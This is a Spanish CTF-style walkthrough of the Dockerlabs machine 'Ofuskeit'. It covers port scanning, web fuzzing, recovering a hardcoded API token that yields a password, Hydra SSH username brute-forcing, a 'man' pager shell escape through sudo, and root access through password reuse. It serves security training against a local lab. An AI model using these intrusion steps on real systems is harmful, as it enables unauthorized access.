# Máquina Ofuskeit

Dificultad -> Medio

Enlace a la máquina -> [Dockerlabs](https://dockerlabs.es/)

**Imprescindible tener instalado Docker**. Docker te permite ejecutar programas de forma aislada y portátil, como si cada programa tuviera su propio mini-ordenador dentro de tu PC.

## Despliegue del laboratorio
 Una vez descargada la máquina, debemos realizar los siguientes pasos para tener acceso a la máquina:
 
 En primer lugar veremos que tenemos descargado un zip con dos archivos un .sh y un .tar.
 
 ### Archivos
 
.sh → Script de Linux con comandos. Se ejecuta en la terminal.

.tar → Archivo que agrupa otros archivos/carpetas.

Para el despliegue de la máquina tendremos que ejecutar el siguiente comando:
```shell
sudo bash auto_deploy.sh ofuskeit.tar
```


## Reconocimiento

Antes de nada para saber a que tipo de máquina nos enfrentamos lanzamos una traza ICMP para ver que TTL devuelve y poder identificar el sistema objetivo.
<img width="989" height="224" alt="imagen" src="https://github.com/user-attachments/assets/2159ec7f-1967-49f5-b075-b4e95dda9870" />

Vemos un TTL de 64, por lo que sabemos que es una máquina Linux.

Lanzamos nmap para hacer un reconocimiento de la máquina. Escaneo con TCP Port SYN-SCAN y con 5000 paquetes por segundo para que vaya más rápido. No aplicamos resolución DNS ni protocolo ICMP (ping).

```bash
nmap -sS -p- --min-rate 5000 --open -Pn -n 172.17.0.2 -vvv
```


Encontramos 3 puertos abiertos: 22, 80 y 3000.

<img width="1241" height="714" alt="imagen" src="https://github.com/user-attachments/assets/3f744ca8-c160-4ae1-a626-06b4c5a824f5" />

Para obtener más información sobre ambos puertos lanzamos los scripts de nmap:
```bash
nmap -sCV -p22,80,3000 171.17.0.2 -vvv
```

Sin embargo no obtenemos nada nuevo o relevante. Vamos a enumerar la web y echarle un vistazo.

Mientras buscamos la web, podemos lanzar whatweb y nikto para saber ante que tipo de web nos enfrentamos (Tecnologías, versiones, CMS etc):
```bash
whatweb 172.17.0.2
nikto -h 172.17.0.2
```

Encontramos en ambas, que estamos ante un servidor Debian. Según Nikto parece una versión antigua que puede tener vulnerabilidades:  **Apache/2.4.62**

La web es esto:

<img width="1860" height="832" alt="imagen" src="https://github.com/user-attachments/assets/6cd01511-14df-4afd-b500-acb0f8fcfc38" />


En diagnóstico tiene un apartado para poder enviar un mensaje.

Viendo todo esto ya sospechamos varias cosas.

## Explotación
Vectores de ataque que podemos enumerar:

1. Versión insegura de Apache
2. Fuzzing de la web
3. Análisis del contenido de la web y posibles ataques como XSS.


**1.Versión insegura de Apache**

Tras buscar exploits en el nevagadorm metasploit y searchsploit no encontramos niguno bueno para poder acceder al servidor. Descartamos este vector de ataque de momento.

**2.Fuzzing de la web**

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/dirb/wordlists/common.txt -x env,bak,html,txt,backup,js
```
Encontramos alguna ruta interesante:

<img width="1406" height="642" alt="imagen" src="https://github.com/user-attachments/assets/b20c3332-b5cc-40fc-8d16-5cc8e3197c5d" />

En el api.js encontramos la siguiente información:

```javascript
const express = require('express');
const app = express();
const PORT = 3000;

const tokenValido = "EKL56L4K57657JÃ‘456J74K5Ã‘6754";

app.use(express.json());

app.post('/api', (req, res) => {
  const { token } = req.body;

  if (token === tokenValido) {
    return res.send("âœ… Acceso concedido. ContraseÃ±a chocolate123");
  } else {
    return res.status(401).send("âŒ Token invÃ¡lido.");
  }
});

app.listen(PORT, () => {
  console.log(`ðŸš€ API activa en http://localhost:${PORT}`);
});
```

Parece una filtración de datos en una mala configuración de la web en producción. Sube tokens privados. Esto se llama **Information Disclosure** (exposición de información sensible): el token de autenticación está hardcodeado en un archivo JavaScript accesible públicamente, permitiendo obtener una contraseña mediante la API.

Tenemos un token. Tenemos que hacer una petición POST al puerto 3000 utilizando el token.

Si hacemos un GET a la url en el puerto 3000 nos devuelve: Cannot GET /. Es decir, solo acepta POST.

Queremos identificar de que servicio se trata. Podemos usar netcat y scripts personalizados de nmap:
```bash
sudo nmap -sV --version-all -p3000 172.17.0.2
nc -nv 172.17.0.2 3000
```

Del netcat no obtenemos nada pero del nmap si:

<img width="801" height="120" alt="imagen" src="https://github.com/user-attachments/assets/154f0cbe-27dd-4911-82e1-0ac07b1eda1b" />

Esto confirma que el puerto 3000 ejecuta una aplicación web Node.js con Express.

Y sabemos que tenemos un endpoint: POST /api

Probamos esto para ver como responde:
```bash
curl -i -X POST http://172.17.0.2:3000/api \
-H "Content-Type: application/json" \
-d '{}'
```
<img width="862" height="397" alt="imagen" src="https://github.com/user-attachments/assets/d76eb7ca-7e76-41d9-adad-d9b3093d3b6d" />

Ahora podemos probar con el token. El problema del token que tenemos que es su codificación. El problema es que los caracteres Ã‘ estan mal codificados. Esto ocurre cuando un texto se guarda en una codificación (UTF-8) y después se interpreta utilizando otra (por ejemplo, Windows-1252).

Por eso, aunque copiemos el token, no estamos enviando exactamente el valor que esperaba la aplicación.

Por eso usamos esto en Python para decodificarlo:
```bash
python3
token = "EKL56L4K57657JÃ‘456J74K5Ã‘6754"

token_corregido = token.encode("cp1252").decode("utf-8")

print(token_corregido)
```

Obtenemos el token ya bien: EKL56L4K57657JÑ456J74K5Ñ6754

Probamos de nuevo a hacer la petición POST a la API:

Ahora si!:
<img width="889" height="434" alt="imagen" src="https://github.com/user-attachments/assets/694d1524-c2e0-4d00-80bb-d413010bc331" />

Podríamos hacer la petición también desde Burp Repeater:

```txt
POST /api HTTP/1.1
Host: 172.17.0.2:3000
Content-Type: application/json

{"token":"EKL56L4K57657JÑ456J74K5Ñ6754"}
```

Ahora tenemos una contraseña que puede ser válida para un usuario del SSH. Nos falta encontrar el usuario.

Tenemos que encontrar un usuario. Para ello use crawlers para recolectar palabras de la web, pero ninguna parecía ser nombre de usuario. Por tanto usamos hydra:

```bash
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
-p 'chocolate123' \
ssh://172.17.0.2 -I -f -t 32
```

- -I: ignora la restauración de sesiones anteriores.
- -f: se detiene al encontrar una combinación válida.
- -t 32: utiliza 32 tareas paralelas.

Encontramos un user admin:

<img width="1889" height="410" alt="imagen" src="https://github.com/user-attachments/assets/b003c722-83c8-44ce-afed-bcd3848c91c8" />

Entramos en su sesión ssh:

> Si falla el SSH la primera vez como a mi es porque teníamos una clave privada antigua de otra sesión que apuntaba a la misma Ip: ssh-keygen -f '/home/kali/.ssh/known_hosts' -R '172.17.0.2'

<img width="1758" height="574" alt="imagen" src="https://github.com/user-attachments/assets/838166e3-8fc0-47c9-ac1d-793b0d4a7bbf" />


## Escalada de privilegios

Somos admin y queremos escalar a root.

Probamos los comandos típicos:
```bash
sudo -l
```

Encontramos que:  dmin puede ejecutar el programa man con los permisos de balulito, sin introducir contraseña. El problema es que man puede permitir escapar a una shell mediante su paginador, dependiendo de cómo esté configurado. 

Usamos GTFOBins. GTFOBins documenta cómo abusar de programas legítimos cuando tienen permisos especiales.

Desde la sesión SSH como admin, ejecutamos:
```
sudo -u balulito man man

# Una vez dentro del manual, probamos
!/bin/bash
```

Somos balulito. 


Seguimos probando vectores de escalada a root:
Identidad y grupos:
```bash
id
groups
```

Archivos del usuario:
```bash
ls -la /home/balulito
```

Archivos con permisos interesantes:
```basgh
find / -perm 4000 2>/dev/null
find /home -type f -ls 2>/dev/null
```

Procesos en ejecución:
```
ps aux
```

Tareas programadas:
```bash
ls -la /etc/cron* /var/spool/cron 2>/dev/null
```

Capacidades Linux:
```bash
getcap -r / 2>/dev/null
```

Tras investigar todas las vías de escalada, encontramos como ser root probando y de la forma más tonta.

Basta con hacer su y reutilizar la contraseña de admin (chocolate123):
```bash
su - root
```
<img width="889" height="190" alt="imagen" src="https://github.com/user-attachments/assets/9b33df3b-7672-4ea9-81e0-f79a603432bd" />

> Se podría haber hecho desde admin también, no era necesario acceder a balulito.

Hemos resuelto la máquina!

